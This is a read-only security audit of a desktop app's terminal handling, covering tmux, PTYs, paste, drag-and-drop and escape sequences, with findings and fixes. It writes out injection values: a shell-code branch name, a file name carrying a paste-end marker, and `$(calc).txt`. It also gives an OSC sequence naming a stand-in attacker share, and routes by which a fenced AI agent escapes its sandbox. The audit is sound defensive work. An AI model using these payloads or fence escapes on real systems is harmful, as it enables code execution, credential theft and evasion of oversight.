# 11 Terminals: PTYs, tmux, session host, terminal output — full threat reanalysis 2026-12-23

HEAD `cdc8abfad`. Read-only review. The app was not run; "confirmed" below says exactly which part was shown to work.

## Coverage

**Files read whole:** `src-tauri/src/quote.rs`, `commands/terminal.rs`, `commands/power.rs`, `services/tmux_local.rs`, `terminal/pty_child.rs`, `terminal/replay_trim.rs`, `services/session_host/{mod,server}.rs`, `services/session_host/win/{pipe,job}.rs`, `services/session_mux/keys.rs`, `mobile-web/src/terminal/passwordPrompt.ts`; `src/components/terminal/{TerminalView,TerminalSignInCard,TerminalServerChips,PathLinkHint}.tsx`; `src/lib/terminal/{terminalControl,terminalDrop,terminalUrls,pathCandidates,linkRoute,serverUrls,serverWatch,pathLinkProvider,pathLinks,copyText,terminalSelection,terminalInput,shellScriptRun}.ts`; `src/lib/files/droppedFiles.ts`; `docs/context/invariants_{backend,frontend}.md`.

**Files read in part:** `terminal/mod.rs` (non-test code), `terminal/host_pty.rs` (1–400), `services/terminal_service.rs` (1–900), `services/launch_prep.rs` (`prepare`, session plans), `services/remote/ssh_exec.rs` (command builders, tmux scripts), `services/session_host/{protocol,screen,table,route,launch,cmdline,client,copies}.rs` and `win/mod.rs`, `services/session_mux/{mod,tmux}.rs`, `services/local_pipe.rs`, `services/proc_table.rs` (1–330), `services/agent/agent_bin.rs`, `services/agent/agent_bin/shell_path.rs`, `commands/credentials.rs` (non-test), `pty_log.rs`, `terminal_locale.rs`, `process_lease.rs`, `timer_lease.rs`, `run_heartbeat.rs`, `commands/os_clock.rs`, `paths.rs` (PATH builders, helper lookup), `services/openvpn.rs` (phone connect), `lib.rs` (exit teardown to the git-peer step), `services/git/git_peer.rs` (HEAD parsing, pairing), `GitHistory.tsx` (lockstep part), `lib/remote/hpc/slurm.ts`, xterm 6 `InputHandler.ts` (window options, status-string reports) and `Clipboard.ts`.

**Skimmed only (signatures or program spawns):** `commands/monitor.rs`, `sysstat*.rs`, `gpustat.rs`.

**Not read (time):** `services/session_host/win/conpty.rs`, `services/session_mux/winhost.rs` (only its `paste` line), `src/components/embed/pdf/textSelection.ts`, `services/mobile_control/scheduler.rs` outside its delivery code, and the test modules. The desktop's auto-answer path (question detection) is reviewer 07's; only its terminal-side sinks were looked at here.

**Synthetic checks run** (`work/11/`; private tmux sockets only):

| Script | What it showed |
|---|---|
| `pty_tests.py` | A: a quoted, bracket-pasted file name holding `ESC[201~` ran a command in bash. B: tmux 3.6 passthrough switched the outer terminal's bracketed paste off, and it stayed off. C: an env value ending in `;` makes `new-session` fail. |
| `branch/` | git accepts the branch name `x;touch${IFS}PWNED;#`; the app's exact command line with that name ran the `touch` in interactive bash. |
| `shim/run.sh` | tmux login bash with Ubuntu's stock `~/.profile`: `command -v claude` names `~/.local/bin/claude`, not the shim that was first on `PATH`. |
| `shim/quit.sh` | A `nohup` child of a shell pane is still alive after `kill-session` alone. |
| `replay_cost.mjs` | Node port of the loops in `replay_trim.rs` (costs in F11-3). |
| `regex_cost.mjs`, `paste_nested.mjs` | URL-trim cost (F11-7); nested paste end markers survive two one-pass strips (hardening note 1). |

## New findings

Counts: 0 high, 4 medium, 5 low.

### F11-1 "Resolve in terminal" types an unquoted branch name into an unfenced local shell — severity: medium — tier 4 — confidence: confirmed (git's name rule and the command line; the full app flow was not run) — platforms: Linux and macOS confirmed by shell rules; Windows shells not checked
- **Attack.** A remote project with git lockstep has a branch whose name holds shell code, such as `x;touch${IFS}pwn;#`. A compromised host can offer it as its HEAD, or a fenced agent can create and check it out in the local mirror. When the two sides diverge, the git view offers "Resolve in terminal". One click runs the code as the user, outside any fence.
- **Path.** `parse_head` takes the name as git prints it (`src-tauri/src/services/git/git_peer.rs`, `parse_head`). At pairing the host's branch name becomes the mirror's HEAD (`git_peer.rs`, `symbolic-ref HEAD refs/heads/{name}`). → `lockstep.localHead.name` → `resolveInTerminal` builds `` `git log --oneline --graph HEAD ${NAMES.gitRefPeer}/${branch}` `` as `initialInput` of a `kind: "shell"`, `location: "local"` tab (`src/components/files/GitHistory.tsx`, ~966–988; button ~1419) → typed and submitted into the shell.
- **Why the defences miss it.** `valid_rev` guards git argv, not a shell line, and refuses only whitespace, control characters and a leading `-`. Git itself allows `;`, `$`, `(`, `|` and backticks. The hardened git wrappers are not involved, because this is text typed into a shell.
- **Impact.** Host code execution from a remote host, or a fence escape for a local agent, behind one click the app itself recommends.
- **Fix.** Quote the ref with `shellQuote(…, currentPlatform())` from `src/lib/terminal/pythonRun.ts`, as the other typed command lines do.

### F11-2 On a stock Ubuntu/Debian profile, a CLI typed into a shell tab skips the shim and runs unfenced — severity: medium — tier 3 — confidence: confirmed (tmux + bash + stock `~/.profile`; not run in the app) — platforms: Linux
- **Attack.** The user types `claude` in a shell tab, expecting the fence the app promises. If they have their own copy in `~/.local/bin` or `~/bin`, that copy starts instead, on the real home and with no fence. Hostile project content that steers the agent then acts with the user's full rights.
- **Path.** The shim folder is put first on the shell tab's `PATH` (`paths::effective_path`; `terminal/mod.rs` `build_command`). tmux starts the shell as a login shell. Ubuntu's and Debian's default `~/.profile` then runs `PATH="$HOME/.local/bin:$PATH"` (and the same for `~/bin`), so the user's copy comes before the shim. The hook that repairs this returns at once unless the OS is macOS (`src-tauri/src/services/agent/agent_bin/shell_path.rs`, `apply`).
- **Why it is not simply #2364.** That to-do records only Debian's `/etc/profile`, which resets `PATH`, and says Ubuntu's does not. True of `/etc/profile`, but the per-user `~/.profile` has the same effect on both. There is no threat-model row. `docs/help/claude-code.md:21` names `~/.local/bin/claude` as the place the native installer uses, so the precondition is common among people who used the CLI before the app.
- **Impact.** Breaks the AGENTS.md invariant "A CLI typed into a shell tab runs through the `agent_bin` shim, fenced", silently.
- **Fix.** Let `shell_path::apply` run on Linux too; its own comment says the hook would work there. Correct #2364 and add a threat-model row.

### F11-3 Printed output can grow and stall the replay code while it holds the one lock every terminal needs — severity: medium — tier 2 (`cat` of a hostile file, a remote host's output) to 3 — confidence: confirmed by code; costs from a port, not measured in the app — platforms: all
- **Attack.** A program prints many different terminal-mode sequences, or many alternate-screen switches, or a long run of colour codes. The app keeps state for each with no limit. Every terminal in the app then stalls, and memory grows.
- **Path.** PTY output → `route_chunk_at` takes the global `routes()` lock (`terminal/mod.rs` ~500) → `retain` / `push_pending` (~265–293), also `route_scrollback`, `route_wake_scrollback` and `emit_replay` → `replay_trim.rs`:
  - `ScreenState.sgr` gains one string per colour code and is emptied only by a reset (`ESC[0m`, `ESC[m`, a terminal reset).
  - `ScreenState.modes` and `osc` are lists searched from the start for every entry.
  - `find_cut` copies the whole phase list at each alternate-screen entry.
- **Measured on the port.** 65 536 modes (about 393 KB of output) cost about 1 s, and about 1 s again for each repeat. 1 MB of alternate-screen pairs cost 1.2 s; 2 MB cost 15.5 s. Computed, not measured: 100 MB of `ESC[1m` keeps about 1.4 GB.
- **Why the defences miss it.** The pending and retained buffers have byte caps, but the state carried beside them has none.
- **Reach.** Tabs without tmux get the bytes directly (Host session, containers, ssh without tmux, Windows). tmux redraws its own screen and so filters most of it, but `allow-passthrough on` (F11-5) lets the raw sequences through. Ordinary programs that end styles with `ESC[22m`/`ESC[39m` and never reset also grow `sgr` slowly.
- **Impact.** Whole-app terminal stall and memory growth from text.
- **Fix.** Replace `sgr` by the current attribute set (or cap it), cap `modes` and `osc` at a few hundred entries, and store one index instead of a copied list in `find_cut`.

### F11-4 Dropping a file whose name holds control characters runs a command in a shell tab — severity: medium — tier 4 — confidence: confirmed for the pasted bytes in bash; the drag itself was not run — platforms: Linux, macOS (Windows file names cannot hold these characters)
- **Attack.** A cloned project or an unpacked archive holds a file whose name contains `ESC[201~`, a line-clear and a carriage return around a command. The user drags it into a shell tab to get its path. The command runs.
- **Path.** `onDrop` (`TerminalView.tsx` ~2838–2853) → `pty_drop_files` → `drop_file` returns the raw path for a local shell tab (`commands/terminal.rs:472–474`) → `dropText` quotes it (`terminalDrop.ts:51`) → `term.paste`. xterm 6 adds the paste markers but leaves ESC in the text.
- **Why the defences miss it.** Shell quoting is correct, but the line editor reads the end-of-paste marker before the shell parses quotes. Agent tabs are safe: `inbox::safe_name` strips control characters.
- **Impact.** Command execution as the user in an unfenced shell. Same sink as gap 137, with a new source that needs no clipboard.
- **Fix.** Refuse a path with control characters in `drop_file`, and put one shared sanitiser in front of every `term.paste` (drop ESC and the rest of C0/C1 except tab and newline). That closes gap 137 too.

### F11-5 `allow-passthrough on` lets printed bytes change the outer terminal behind tmux — severity: low — tier 2 — confidence: confirmed (tmux 3.6) — platforms: Linux, macOS
- **Attack.** Text in a tmux-backed tab wraps `ESC[?2004l` in tmux's passthrough. The app's terminal stops marking pastes, and tmux, which thinks the mode is still on, never restores it. A later multi-line paste is then run line by line.
- **Path.** `tmux_local.rs` ~699–705 sets the option on every session, so that a CLI's wrapped clipboard copy works → raw bytes reach xterm.
- **Impact.** Takes away a paste protection for that tab, and carries F11-3 into tmux tabs.
- **Fix.** Keep the option, but filter in the frontend for tmux-backed tabs: accept only OSC 52 from a passthrough, or re-assert bracketed paste before `term.paste`.

### F11-6 A clean quit does not reap background processes of tmux-backed local tabs — severity: low — tier 0 — confidence: confirmed (tmux behaviour plus code) — platforms: Linux, macOS
- **What happens.** A process that ignores hang-up (`nohup`, a daemonising dev server, or something a project script left behind) keeps running after the user quits.
- **Path.** `RunEvent::Exit` → `kill_all` walks the children of the PTY's own process, which is only the tmux client → `kill_app_sessions` runs a bare `kill-session` per session (`tmux_local.rs` ~115; `session_mux/tmux.rs` `kill_app_sessions`). Closing a single tab does walk the pane's tree first (`TmuxMux::kill`, `reap_target` + `reap_child_subtree`).
- **Why it matters.** AGENTS.md says `kill`/`kill_all` reap the whole child subtree, and the exit code's own comment says no inner process outlives the app. Local shell tabs are tmux-backed by default. Fenced agents are not affected: their pid namespace ends with the fence.
- **Fix.** Use the default `kill_app_sessions_in` (which calls `kill`) for the app's server too, with one shared process-table reading and immediate mode at exit.

### F11-7 Quadratic URL trimming on the window's main thread — severity: low — tier 2 — confidence: confirmed (regex cost); effect in the app not measured — platforms: all
- **What happens.** `TRAILING_PUNCT` (`terminalUrls.ts:24`) is retried from every position in a long run of punctuation. A joined URL of 8 000 characters costs about 32 ms and one of 16 000 about 121 ms, on each scan of the screen.
- **Bound.** Joining stops at 40 rows and a new URL starts a new chain, so this is lag, not a hang.
- **Fix.** Trim with a loop from the end.

### F11-8 A program can write the clipboard while the app's window is not focused — severity: low — tier 2 — confidence: confirmed by code — platforms: all
- **What happens.** The OSC 52 gate checks that the pane is the focused pane (`TerminalView.tsx` ~1414; `focusedRef` is set from a prop at 603), not that the window has focus. Output can replace the clipboard while the user works in another program, against the stated purpose in the comment above it.
- **Bound.** Control characters are stripped, line breaks become spaces, length is capped, and a toast appears, but only in the unfocused window.
- **Fix.** Also require `document.hasFocus()`.

### F11-9 A folder name or environment value ending in `;` breaks the tmux launch — severity: low (functional) — tier 2 — confidence: confirmed on tmux 3.6 — platforms: Linux, macOS
- **What happens.** tmux treats an argument that ends in `;` as a command separator. The comment at `tmux_local.rs` ~642 says such a value arrives as written. A project folder named `foo;` puts `PROJECT_DIR=/…/foo;` on the command line, and the tab fails with `unknown command: -e`.
- **Impact.** Tabs of that project do not open. No execution was found: what follows the split is the app's own argv, not attacker text.
- **Fix.** Escape a trailing `;` as `\;` in every value placed on a tmux argv.

## Status of recorded gaps in this area

| Gap | Recorded status | Status now | Evidence |
|---|---|---|---|
| 4 | Fixed on tmux ≥ 3.2 | Holds; older tmux still leaks, as recorded | `tmux_local.rs` `SECRET_ENV`, `update-environment` slots |
| 17 | Fixed | Holds | `terminal_service.rs` 517–778; `launch_prep.rs` 1054 |
| 18 | Fixed | Holds | `terminal/mod.rs` 1634–1659, `on_tab_gone(&id, seq)` ~1996 |
| 43 | Fixed | Holds | `tmux_local.rs` ~649–671 (`remain-on-exit`, no trailing shell) |
| 44 | Fixed | Holds; residual unchanged | `mobile_control/pty_bridge.rs` 721–790 |
| 99 | Fixed | Holds | `session_mux/tmux.rs` `keep_dim`; `ssh_exec.rs` ~1234 |
| 114 | Low, open | Plain-text paste part closed; the rest is 139 | `terminalDrop.ts` 134–162 |
| 137 | Medium, open | **Still open, one more source** (F11-4) | `TerminalView.tsx` 1523–1536; `clipboard.rs` ~167. `textSelection.ts` not re-read |
| 139 | Low, open | Still open; `drop_file` follows links and takes any regular file | `commands/terminal.rs` 468–480 |
| 140, 177 | Low, open | Left to reviewer 07 | — |
| 141 | Low, open | Still open: host and link are shown, but the code goes to the pane that printed the link | `TerminalSignInCard.tsx`, `onSendCode` |
| 155 | Low, open | Still open for the hover case: 24 MiB cap, no pixel cap | `PathLinkHint.tsx` `MAX_HINT_PICTURE` |
| 157 | Fixed | Holds: `sudo -k` runs in the script's cleanup, on exit and on signals | `services/openvpn.rs` ~612–644 |
| 158 | Fixed | Holds; residual as recorded. The match only ever hides text | `mobile-web/src/terminal/passwordPrompt.ts` |
| 168 | Low, open | Still open | `terminal/mod.rs` ~2833; `paths.rs` 662 |

## Threat-model rows that are stale, false or missing

- **To-do #2364** ("Ubuntu's does not"): incomplete. Ubuntu's default `~/.profile` has the same effect (F11-2).
- **Gap 114** ("Low, open"): its plain-text half is closed in the code and row 139 already says so; row 114 should point there.
- **"Drop files from Finder"** (line 717, ✅): right about where paths come from, silent about what a file name can hold. Add F11-4.
- **"Run / terminal / build / TeX compile"** (line 709): does not mention the command lines the app itself types into shell tabs (`initialInput`: git resolve, SLURM log, Python and script runs, VPN). F11-1 is one of them.
- **"Saved remote password / login PTY"** (line 718): holds. Pasting is bound to the exact backend-built spawn, not to prompt text. No row says that after a successful login the same PTY is the remote account's shell.
- **No row at all for:** the Windows session host pipe; tmux passthrough; the replay/trim state; the server chips and port forward offered from terminal text (the forward asks first and names both ends); the terminal title shown in the tab hover card. OSC 52 is only a clause at line 261.

## Invariants checked

- **`kill`/`kill_all` reap the whole subtree → broken at quit** for tmux-backed local tabs (F11-6). Holds for a single tab close and for tabs without tmux, except processes already re-parented to init.
- **A CLI typed into a shell tab is fenced → broken on common Linux profiles** (F11-2).
- **Install tree only on `agent_launch_path` → holds** for shell tabs, tmux clients and helpers (`effective_path` filters it out); the Host session exception is gap 168.
- **The fence fails closed → holds** in `launch_prep::prepare`.
- **Session state only in the state folder, `open_apps` never adopted → holds** (`terminal_service.rs` ~897).
- **Saved passwords go only into a backend-spawned login → holds** (`commands/credentials.rs`).
- **Terminal reports that type back → holds.** xterm's window options are left at their defaults, so title and size reports are off. The status-string replies have fixed shapes and carry no text from the output.
- **Exit teardown → present** for the listeners, proxies, PTYs, port forwards, runtimes, VPN, containers and VMs, apart from F11-6. The SSH master kept by `ControlPersist` is a documented exception.

## Hardening notes (not vulnerabilities)

1. **Windows paste marker.** `session_host/client.rs` `paste` and `screen.rs` `paste_chunk` each remove `ESC[201~` in one pass. A marker nested twice survives both (`paste_nested.mjs`). Remove ESC instead. On tmux, `paste-buffer -p` text is not stripped at this layer at all; whether the scheduler's own message cleaning covers it was not checked.
2. **Session names from an adopted layout** are not checked before the tmux wrap, so a layout the user chooses to adopt could attach to an existing session of that name. Apply `valid_tmux_session_name` and the app prefix there.
3. **Remote `kill-session -t <name>`** matches by prefix; use `=<name>` where the host's tmux supports it, as other host targets do.
4. **`setTabTitle`** only trims. Cap the length and drop control and text-direction characters before the hover card shows it.
5. **The stored-environment deny list** lacks `BASH_FUNC_*`. It is reachable only through the app's own state folder today.
6. **The "Interactive job" command** (`slurm.ts` `buildInteractiveCommand`) joins form fields unquoted. The user types them, so this is a correctness matter unless a file ever pre-fills them.
7. **`pty.log`** is created with the default umask. It holds lifecycle events only, never typed text or arguments.
8. **`nvidia-smi` and `ioreg`** are resolved on the user's `PATH`, not from the root-owned folders first. Adding them to `TRUSTED_HELPERS` is one line.
9. **Windows session host:** no finding. Owner-only pipe, token, peer check, frame and queue limits all present. Clamp resize sizes, and check whether an unterminated OSC can grow the screen parser.

## Second pass

Read-only, same commit (`cdc8abfad`). No app run, no build. One new scratch check: `work/11/winquote.mjs`.

### Now read whole (non-test code)

- **Windows session host:** `session_host/win/{conpty,mod}.rs` (mod: 1–60 plus what pass 1 covered), `session_mux/winhost.rs`, `session_host/client.rs`, and the parts of `screen.rs`, `protocol.rs`, `table.rs`, `route.rs` that were open.
- **Terminal:** `terminal/host_pty.rs`. `terminal/mod.rs` (1–3149, the rest is tests), `tmux_local.rs`, `session_host/server.rs` and `TerminalView.tsx` were already read whole in pass 1.
- **Monitor:** `commands/monitor.rs`, `sysstat.rs`, `sysstat/{pressure,mach,mac_proc,macos}.rs`, `gpustat.rs`.
- **`src/lib/terminal`:** the modules that were open, among them `pythonRun`, `pythonMainCache`, `runArgsFormat`, `shellScriptRun`, `terminalSpawn`, `tmuxSession`, `terminalRegistry`, `sleepingPtys`, `sessionHostNotice`, `keyboardSelect`, `terminalScroll`, `terminalDrop`, `terminalInput`.
- **Read in part, for the inventories:** `mobile_control/scheduler.rs` (92–98, 295–437, 548–680), `ssh_exec.rs` (405–645), `agent_tasks.rs` (146–200), `shared/agentComposer.ts` (1–260), `slurm.ts` (240–425).
- **Still not read:** `embed/pdf/textSelection.ts`; the rest of `launch_prep.rs`, `ssh_exec.rs` and `scheduler.rs`; the phone's composer key by key (reviewer 17).

### New findings

### F11-10 On Windows, text printed in an agent tab can make the app contact an attacker's network share — severity: medium — tier 3 (an agent, or a program it runs, prints a sequence) with real preconditions — confidence: plausible (path confirmed by code; not run on Windows) — platforms: Windows, with the experimental session host and Mobile access on
- **Attack.** Output in a hosted agent tab contains `ESC ] 9;9;\\attacker.example\share BEL`, the "current folder" report. When the app next builds the phone's tab list it asks the disk to resolve that path. For a network path Windows connects to the named machine and offers the user's sign-in.
- **Path.** `session_host/screen.rs` 71–75 and 337–356 (`osc_cwd`) store the path as given. OSC 7 does the same for `file://x//host/share`. It has no check beyond "not empty". → `server.rs` 228–230 → `winhost.rs` 441 (`SessionInfo.cwd`) → `mobile_control/discovery.rs` 1639–1643 (`live_of`) → 2558–2560 → `canonical_below_any` 1438–1442, `path.canonicalize()`.
- **Why the defences miss it.** Gaps 53 and 129 closed this for paths in TeX files, by refusing the spelling before touching the disk (`synctex.rs:643 is_network_path`). This source does not use that check. On Linux and macOS tmux reads the folder from the kernel, not from text, so they are not affected.
- **What would refute it.** The Windows console layer (ConPTY) dropping or rewriting OSC 7 and 9;9 before the host reads them. That needs a Windows machine.
- **Impact.** The user's network sign-in is offered to a machine the attacker picks. The tab can also hide itself from the phone by reporting a folder outside the project.
- **Fix.** Refuse network and device paths in `osc_cwd` with the existing `is_network_path`, and cap the length.

### F11-11 On a Windows desktop, a dropped or run path is quoted for `cmd` whatever shell reads it — severity: low — tier 4 — confidence: confirmed for the quoting (`winquote.mjs`), plausible for the drop into PowerShell (not run) — platforms: Windows desktop
- **Attack.** The user drops a file named `$(calc).txt` into a tab where PowerShell is running, then presses Enter on the line. Inside `"…"` PowerShell runs `$( … )`. The name is legal on Windows.
- **Path.** `pythonRun.ts` 61–64 (`"` with doubled quotes) chosen by the desktop's own OS (`currentPlatform`, 197), used by `terminalDrop.ts` 49–52. The default shell tab is `cmd.exe` (`terminal/mod.rs` 2684–2690), which is why this needs PowerShell started by the user or by an install tab.
- **Second effect, no gain for an attacker.** The same choice is used for Python Run and Debug of a file on a **remote** Linux host (`pythonRun.ts` 409, 434). The remote shell then expands `$( … )` in the file name. The user asked to run that file, so its content could do the same. It is a correctness bug: such names run the wrong file. Drops into a remote tab are safe, because the uploaded name is cleaned (`inbox::safe_name`).
- **Fix.** Pick the quoting from the shell that reads the line: POSIX for any remote or container tab; refuse `$` and backtick for a local Windows drop.

### Corrections to the first pass

- **F11-6 does not apply on Windows.** The session host ends each session's Job Object (`winhost.rs`, `KillPrefix`), which takes background children with it. It stays valid for Linux and macOS.
- **Hardening note 9 is settled.** ConPTY sizes are already clamped (`conpty.rs` `coord()`, 1 to 32 767). An unterminated OSC cannot grow the screen parser: `vt100` 0.18.1 builds `vte` 0.15.0 without its `std` feature, and `vte` then keeps at most 1,024 bytes of the string.
- **Hardening note 1:** the tmux half is answered. Scheduled and collected prompts pass `agent_tasks::sanitize_message` (146–155), which drops every control character but newline, so no paste marker survives.
- **F11-4 stands**, and the inventory below shows it is the only member of its class.
- **F11-1 stands**, and it is the only place where a name from a repository is typed unquoted.

### F11-2: the code, and the order a stock login shell ends up with

`src-tauri/src/terminal/mod.rs` ~2832 (`build_command`):

```rust
let path = if crate::services::agent_fence::is_agent(opts) && !opts.mux_wrapped {
    crate::paths::agent_launch_path()
} else {
    crate::paths::effective_path()
};
if let Some(path) = path { cmd.env("PATH", path); }
```

`src-tauri/src/paths.rs` 637–642, and 441–442 for the first entry:

```rust
pub fn effective_path() -> Option<std::ffi::OsString> {
    let mut paths = extra_path_dirs();
    paths.extend(inherited_path_dirs());
    paths.extend(fallback_path_dirs());
    std::env::join_paths(&paths).ok()
}
// base_path_dirs():
let mut dirs = vec![crate::services::agent_bin::bin_dir()];
dirs.extend(supplemental_path_dirs_for( … ));   // ~/.local/bin, ~/.cargo/bin, …
```

`services/agent/agent_bin/shell_path.rs` 39–42, the repair that Linux does not get:

```rust
pub fn apply(opts: &mut PtyOptions) {
    if !cfg!(target_os = "macos") || !opts.args.is_empty() {
        return;
    }
```

| Step | `PATH`, first entries |
|---|---|
| What the app gives the tab | shims : `~/.local/bin` : `~/.cargo/bin` : … : inherited |
| Ubuntu, after `/etc/profile` | unchanged (this machine's file sets no `PATH`) |
| Ubuntu, after the stock `~/.profile` (`/etc/skel/.profile` 21 and 26) | **`~/.local/bin` : `~/bin` (if present) : shims** : … |
| Debian, after `/etc/profile` (#2364) and the same `~/.profile` | `~/.local/bin` : `~/bin` : system folders. **No shims at all** |

Checked with tmux, a login bash and the stock file (`work/11/shim`): `command -v claude` gave `~/.local/bin/claude`. Not checked in the app.

**What would refute it**, for one user or in general:

- `echo $PATH; command -v claude` in a real Linux shell tab names the shim folder first.
- The login shell is zsh or fish, which do not read `~/.profile`.
- A `~/.bash_profile` or `~/.bash_login` exists and does not read `~/.profile`.
- The user has no copy of the CLI in `~/.local/bin` or `~/bin`. The shim is then the only match.
- The user's tmux sets a `default-command` that starts a non-login shell.
- A startup file of the user's puts the shim folder in front again.

### System monitor

- **Programs started.** Linux, macOS and Windows samples start none; they read `/proc`, Win32 or `libproc`. Only the graphics readings start one: `nvidia-smi` (`gpustat.rs` 731, 840) and `ioreg` (356), with fixed arguments and output parsed defensively. The remote sample is one constant script over ssh; nothing is filled in but `_CAREFUL=0` or `1`.
- **Other users' processes.** On Linux the local list includes every user's processes with the full command line. It is shown in the monitor pane only. The phone never gets it, and any local user can read the same data. On macOS and Windows other users' command lines are not read. In careful (cluster) mode a remote list hides other users.
- **No kill button** or other write exists behind this pane.
- **Hardening.**
  - The remote script turns NUL into a space but leaves newlines (`tr '\0' ' '`). Another user on a shared host can put newlines in a command line and forge rows, names or section marks in the pane. Display only. Translate newlines too.
  - `nvidia-smi` and `ioreg` have no time limit. A hung driver leaves one more blocked thread and process per poll. Use `output_within`.

### Inventory 1: text the app types on its own

"Shell" means the user's own shell, **not fenced**, unless stated. "Agent" means the CLI's input box; a local agent is fenced, except the root console's Host session.

| Place | Where the text comes from | Quoting | Target | Verdict |
|---|---|---|---|---|
| "Resolve in terminal" `GitHistory.tsx` 971–984 | branch name of the repository | **none** | local shell, submitted | **F11-1** |
| File drop, shell tab `terminalDrop.ts` 49–52, `commands/terminal.rs` 472–474 | any file name on disk | shell quotes; control characters kept | local shell, not submitted | **F11-4**; Windows: F11-11 |
| File drop, agent or remote tab | name cleaned by `inbox::safe_name` 93–138 | letters, digits, `.`, `-`, `_` | agent or remote shell | safe |
| Image paste `commands/terminal.rs` ~542–611 | fixed name in the app's folder | shell quotes | shell or agent | safe |
| Text paste `TerminalView.tsx` 1523–1536 | clipboard | none | any tab | gap 137 |
| Python Run, Debug `pythonRun.ts` 76–115 | file path, interpreter, user's arguments (raw by design) | `shellQuote` | local or remote shell | no gain: running that file is the request; F11-11 for Windows |
| Script Run `shellScriptRun.ts` 63–80, `FileTree.tsx` 2453 | relative file path, user's arguments | `shellQuote` | local or remote shell | same |
| SLURM log `slurm.ts` 276–278 | output path the scheduler reports for the user's own job | POSIX | cluster shell | safe |
| SLURM interactive job `slurm.ts` 385–396 | form fields the user types | none | cluster shell | correctness only (note 6) |
| Development build log `DevBuildIndicator.tsx` 219 | app's own path | POSIX | shell | safe |
| VPN from the phone `MobileBridgeHost.tsx` 1181–1192, `openvpn.rs` 651–711 | script the backend wrote | POSIX | root shell tab | safe (gap 157 holds) |
| Install, update, remove buttons `installCommand.ts` 147–163 | constant lines from the registry | constant | shell | safe |
| … package update `app_update/deb.rs` 22–29 | staged path and digest | POSIX | shell, `sudo` | safe |
| … Ollama service lines `commands/ollama.rs` 2450–2472, 2909–2933, 3034–3040 | chosen folder (checked by `models_path_is_safe`), values from fixed lists | POSIX or fixed list | shell, `sudo` | safe |
| … voice models `voice/models.rs` 225–239, `piper.rs` 333–350 | script the app writes | per shell | shell | safe |
| … agent on a remote machine `commands/agents.rs` 195–262 | registry script, saved user and host | `shell_quote` | shell, then ssh | safe; the tab is never marked as a login |
| … container image `sandbox.rs` 1640–1663 | app's own folder | per shell | bash or PowerShell | safe |
| … VM image `services/vm.rs` 873–876, 994–997 | app's own folder | bare `'…'` | shell | not attacker-controlled; on Windows it is typed into `cmd`, which does not treat `'` as a quote, so it probably fails |
| … custom agent `CustomAgentDialog.tsx` 119 | the user's own command | as typed | shell | by design |
| CLI sign-in tabs `signInTab.ts` 27–31, `AssistantCards.tsx` 38–39 | registry program and arguments | constant | shell or agent | safe |
| Sign-in code card `TerminalView.tsx` 2980–2991 | code the user types | paste markers | the pane that printed the link | gap 141 |
| Saved password `commands/credentials.rs` 423–465 | keychain, never shown to the page | none, on purpose | only the login the backend started, checked twice | safe |
| Saved user name `CredentialPasteBar.tsx` 97 | connection form | none | login terminal, not submitted | safe |
| Opening prompt of a new agent tab (hand-off, scaffold, description, help) `CliHandoffDialog.tsx` 214, `ProjectDialog.tsx` 857, 882, `helpAgent.ts` 182 | fixed sentence and an app-made file name | none needed | agent; held back when a trust question is on screen | safe |
| Scheduled, collected, steering and chat prompts `scheduledAgentInput.ts` 190–227, `agentComposer.ts` `sanitizeAgentMessage` | user, or an agent's own schedule | control characters dropped, newline kept | agent; refused while a dialog or picker is up | safe with a window |
| The same with no window `scheduler.rs` 389–423 | same | `sanitize_message` | agent | dialog case is F07-3 |
| Auto-continue `AgentContinueHost.tsx` 398; helper notice `TabHelperHost.tsx` 37 | fixed text | none needed | agent | with reviewer 07 (gaps 140, 177) |
| Answer buttons, model and effort pickers, `/clear`, `/status`, `/context`, `/effort` (`paneKeys.ts` 20–39 and its callers) | fixed keys and commands, list entries read off the screen | fixed keys | agent; picker rechecks before each key | with reviewer 07 |
| Phone keys, prompts and "send now" `pty_bridge.rs` 295–330, 713–850 | the paired phone | mouse reports dropped; keys by name for "send now" | tabs the phone may open | by design |

**Class result.** Text from a repository or a file name reaches a shell in five places: F11-1, F11-4, Python Run, Script Run and the SLURM log. Only the first two are weaknesses. One shared builder that takes an argument list, quotes for the shell that will read it and refuses control characters would close both and F11-11.

**An agent that has ended does not leave a shell behind to be typed into.** A fenced local pane ends with the agent (`tmux_local.rs` 645–672). A remote agent is started with `exec … -lc`, so its pane ends too (`ssh_exec.rs` 560–639). Container commands are not wrapped in tmux (`launch_prep.rs` ~2014). Only unfenced local commands keep a trailing shell, and no project agent is one on Linux or macOS.

### Inventory 2: escape sequences acted on beyond drawing

xterm 6.0.0 with the fit, web-links and WebGL add-ons only. "Shape" means the reply holds no text taken from the output.

| Family | Handled where | Limit | What it can cause |
|---|---|---|---|
| OSC 0, 2 (title) | `TerminalView.tsx` 1542–1544 → `agentTask.ts` 28–35 → `TabHoverCard.tsx` 247 | trim only; the emulator's own 10 MB per string | a false or very long summary in the hover card, shown as plain text (note 4) |
| OSC 1 (icon name) | emulator only | — | nothing |
| OSC 4, 10, 11, 12 set; 104, 110–112 reset | emulator | — | recolours the pane, can hide text until reset; contrast floor 4.5 helps for foreground on background |
| OSC 4, 10, 11, 12 query | emulator answers | shape | colour digits typed back to the program |
| OSC 7, OSC 9;9 (folder) | window: no handler. Windows session host: `screen.rs` 337–356 | not empty | **F11-10** |
| OSC 8 (link) | `TerminalView.tsx` 817 | http and https only by default; opened through the app's link rules, which show the exact address | a link whose text names another place, shown before opening |
| OSC 9, 777 (notification) | no handler found | — | nothing |
| OSC 52 write | `TerminalView.tsx` 1414–1426, `terminalControl.ts` ~190–214 | focused pane, live output only, 4 096 characters, control characters dropped, newline to space, toast | clipboard replaced; **F11-8** for an unfocused window |
| OSC 52 write, phone | `useTerminalSocket.ts` 272–282 | only within a short wait after the user asked for a sign-in link | a link offered in the sign-in sheet |
| OSC 52 read | refused (`terminalControl.ts` ~199) | — | nothing |
| OSC 133, 633, 1337 (shell marks, image protocol) | no handler | — | nothing |
| DA1, DA2, DSR, cursor position, DECRQM | emulator answers | shape: digits | junk characters at a shell prompt, never a newline; dropped for replayed output (`terminalControl.ts` 34–50) |
| DECRQSS (`DCS $ q`) | emulator, `InputHandler.ts` 3416–3440 | shape; unknown requests get a fixed "no" | same |
| XTVERSION | no reply found in this version | — | nothing |
| Window operations (`CSI … t`) | emulator, all switched off: the app never sets `windowOptions` | — | nothing; title and size cannot be read back |
| Sixel, kitty and other images | no add-on, no handler | 10 MB per string | ignored |
| Other DCS | ignored | 10 MB per string | nothing |
